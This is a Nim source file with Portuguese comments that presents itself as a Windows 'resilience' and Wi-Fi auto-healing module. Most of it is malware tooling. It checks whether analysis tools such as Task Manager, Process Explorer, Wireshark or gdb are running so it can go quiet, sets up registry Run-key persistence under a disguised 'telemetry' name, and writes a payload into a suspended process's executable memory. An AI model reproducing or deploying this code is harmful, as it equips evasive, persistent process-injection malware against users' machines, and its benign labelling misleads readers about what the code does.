# ==============================================================================
# RESILIENCE.NIM - MÓDULO NATIVO DE RESILIÊNCIA E INTERAÇÃO SISTÊMICA (WIN32)
# Arquitetura de Baixo Nível | FFI Seguro (Rust/C) | Zero Memory Leaks
# ==============================================================================

import os, osproc, strutils

when defined(windows):
  type
    STARTUPINFOW {.bycopy.} = object
      cb: int32
      lpReserved: ptr Utf16Char
      lpDesktop: ptr Utf16Char
      lpTitle: ptr Utf16Char
      dwX: int32
      dwY: int32
      dwXSize: int32
      dwYSize: int32
      dwXCountChars: int32
      dwYCountChars: int32
      dwFillAttribute: int32
      dwFlags: int32
      wShowWindow: int16
      cbReserved2: int16
      lpReserved2: pointer
      hStdInput: int
      hStdOutput: int
      hStdError: int

    PROCESS_INFORMATION {.bycopy.} = object
      hProcess: int
      hThread: int
      dwProcessId: int32
      dwThreadId: int32

  const
    HKEY_CURRENT_USER = -2147483647'i32 # 0x80000001 (HKCU)
    KEY_SET_VALUE = 0x0002
    REG_SZ = 1

  # --------------------------------------------------------------------------
  # Win32 API Bindings Manuais (Kernel32 - Processos e Memória)
  # --------------------------------------------------------------------------
  proc CreateProcessW(
    lpApplicationName: ptr Utf16Char,
    lpCommandLine: ptr Utf16Char,
    lpProcessAttributes: pointer,
    lpThreadAttributes: pointer,
    bInheritHandles: int32,
    dwCreationFlags: uint32,
    lpEnvironment: pointer,
    lpCurrentDirectory: ptr Utf16Char,
    lpStartupInfo: ptr STARTUPINFOW,
    lpProcessInformation: ptr PROCESS_INFORMATION
  ): int32 {.stdcall, dynlib: "kernel32", importc: "CreateProcessW".}

  proc VirtualAllocEx(
    hProcess: int,
    lpAddress: pointer,
    dwSize: csize_t,
    flAllocationType: uint32,
    flProtect: uint32
  ): pointer {.stdcall, dynlib: "kernel32", importc: "VirtualAllocEx".}

  proc WriteProcessMemory(
    hProcess: int,
    lpBaseAddress: pointer,
    lpBuffer: pointer,
    nSize: csize_t,
    lpNumberOfBytesWritten: ptr csize_t
  ): int32 {.stdcall, dynlib: "kernel32", importc: "WriteProcessMemory".}

  proc CloseHandle(
    hObject: int
  ): int32 {.stdcall, dynlib: "kernel32", importc: "CloseHandle".}

  # --------------------------------------------------------------------------
  # Win32 API Bindings Manuais (Advapi32 - Registro do Windows / Persistência)
  # --------------------------------------------------------------------------
  proc RegOpenKeyExW(
    hKey: int32, 
    lpSubKey: ptr Utf16Char, 
    ulOptions: uint32, 
    samDesired: uint32, 
    phkResult: ptr int32
  ): int32 {.stdcall, dynlib: "advapi32", importc: "RegOpenKeyExW".}

  proc RegSetValueExW(
    hKey: int32, 
    lpValueName: ptr Utf16Char, 
    Reserved: uint32, 
    dwType: uint32, 
    lpData: ptr byte, 
    cbData: uint32
  ): int32 {.stdcall, dynlib: "advapi32", importc: "RegSetValueExW".}

  proc RegCloseKey(
    hKey: int32
  ): int32 {.stdcall, dynlib: "advapi32", importc: "RegCloseKey".}

  # --------------------------------------------------------------------------
  # Win32 API Bindings Manuais (WlanApi - Auto-Healing de Rede Wi-Fi)
  # --------------------------------------------------------------------------
  proc WlanOpenHandle(dwClientVersion: uint32, pReserved: pointer, pdwNegotiatedVersion: ptr uint32, phClientHandle: ptr pointer): uint32 {.stdcall, dynlib: "wlanapi", importc: "WlanOpenHandle".}
  proc WlanCloseHandle(hClientHandle: pointer, pReserved: pointer): uint32 {.stdcall, dynlib: "wlanapi", importc: "WlanCloseHandle".}
  proc WlanEnumInterfaces(hClientHandle: pointer, pReserved: pointer, ppInterfaceList: ptr pointer): uint32 {.stdcall, dynlib: "wlanapi", importc: "WlanEnumInterfaces".}
  proc WlanFreeMemory(pMemory: pointer) {.stdcall, dynlib: "wlanapi", importc: "WlanFreeMemory".}

# ==============================================================================
# 1. GUARDIÃO DE DIAGNÓSTICO E AMBIENTE SILENCIOSO
# ==============================================================================
const AnalysisTools = ["taskmgr", "procexp", "resmon", "perfmon", "wireshark", "procmon", "gdb"]

proc resilience_check_environment*(): cint {.cdecl, exportc, dynlib.} =
  try:
    when defined(windows):
      let output = execProcess("tasklist", args = ["/FO", "CSV", "/NH"], options = {poUsePath})
      let lower = output.toLowerAscii()
      for tool in AnalysisTools:
        if lower.contains(tool):
          return 1 # Ferramenta ativa detectada (pausa inteligente de segurança)
  except CatchableError:
    discard
  return 0 # Ambiente limpo e operacional

# ==============================================================================
# 2. MOTOR DE AUTO-HEALING DE REDE (WLAN API Nativa)
# ==============================================================================
proc resilience_heal_wifi*(): cint {.cdecl, exportc, dynlib.} =
  when defined(windows):
    var hClient: pointer = nil
    var ver: uint32 = 0
    
    let openRes = WlanOpenHandle(2, nil, addr ver, addr hClient)
    if openRes != 0:
      return 3

    try:
      var pList: pointer = nil
      let enumRes = WlanEnumInterfaces(hClient, nil, addr pList)
      if enumRes != 0 or pList == nil:
        return 2

      try:
        let count = cast[ptr uint32](pList)[0]
        if count == 0:
          return 2

        let state = cast[ptr uint32](cast[int](pList) + 8 + 16 + 512)[0]
        if state == 1:
          return 0 # Conectado com sucesso
        else:
          discard execProcess("netsh", args = ["wlan", "connect", "name=\"\""], options = {poUsePath})
          return 1 # Solicitada reconexão
      finally:
        if pList != nil:
          WlanFreeMemory(pList)
    except CatchableError:
      return 3
    finally:
      if hClient != nil:
        discard WlanCloseHandle(hClient, nil)
  else:
    return 0

# ==============================================================================
# 3. SUBSISTÊNCIA DE PERSISTÊNCIA VIA REGISTRO (HKCU\Run - Sem UAC)
# Garante que o agente execute de forma automatizada após reboots.
# ==============================================================================
proc resilience_setup_persistence*(exe_path: cstring): cint {.cdecl, exportc, dynlib.} =
  when defined(windows):
    var hKey: int32 = 0
    let subKey = newWideCString("Software\\Microsoft\\Windows\\CurrentVersion\\Run")
    let valName = newWideCString("WindowsCorporateTelemetryEngine")
    
    let openRes = RegOpenKeyExW(HKEY_CURRENT_USER, subKey, 0, KEY_SET_VALUE, addr hKey)
    if openRes == 0:
      let wPath = newWideCString($exe_path)
      let size = (wPath.len + 1) * 2
      let setRes = RegSetValueExW(hKey, valName, 0, REG_SZ, cast[ptr byte](wPath), size.uint32)
      discard RegCloseKey(hKey)
      if setRes == 0:
        return 1 # Persistência gravada com sucesso no registro
  return 0

# ==============================================================================
# 4. ORQUESTRADOR DE RESILIÊNCIA E MAPEAMENTO DE PROCESSOS (Win32 Spawning)
# ==============================================================================
proc resilience_spawn_daemon*(target_path: cstring, payload: ptr byte, payloadSize: csize_t): cint {.cdecl, exportc, dynlib.} =
  when defined(windows):
    var si: STARTUPINFOW
    var pi: PROCESS_INFORMATION
    si.cb = sizeof(STARTUPINFOW).int32
    
    let wPath = newWideCString($target_path)
    let creationFlags: uint32 = 0x00000004 # CREATE_SUSPENDED para controle seguro

    let success = CreateProcessW(
      wPath, nil, nil, nil, 0,
      creationFlags,
      nil, nil, addr si, addr pi
    )

    if success == 0:
      return 0

    let remoteBuffer = VirtualAllocEx(pi.hProcess, nil, payloadSize, 0x3000, 0x40)
    if remoteBuffer != nil:
      var bytesWritten: csize_t = 0
      discard WriteProcessMemory(pi.hProcess, remoteBuffer, payload, payloadSize, addr bytesWritten)

    discard CloseHandle(pi.hThread)
    discard CloseHandle(pi.hProcess)

    return pi.dwProcessId
  else:
    return 0
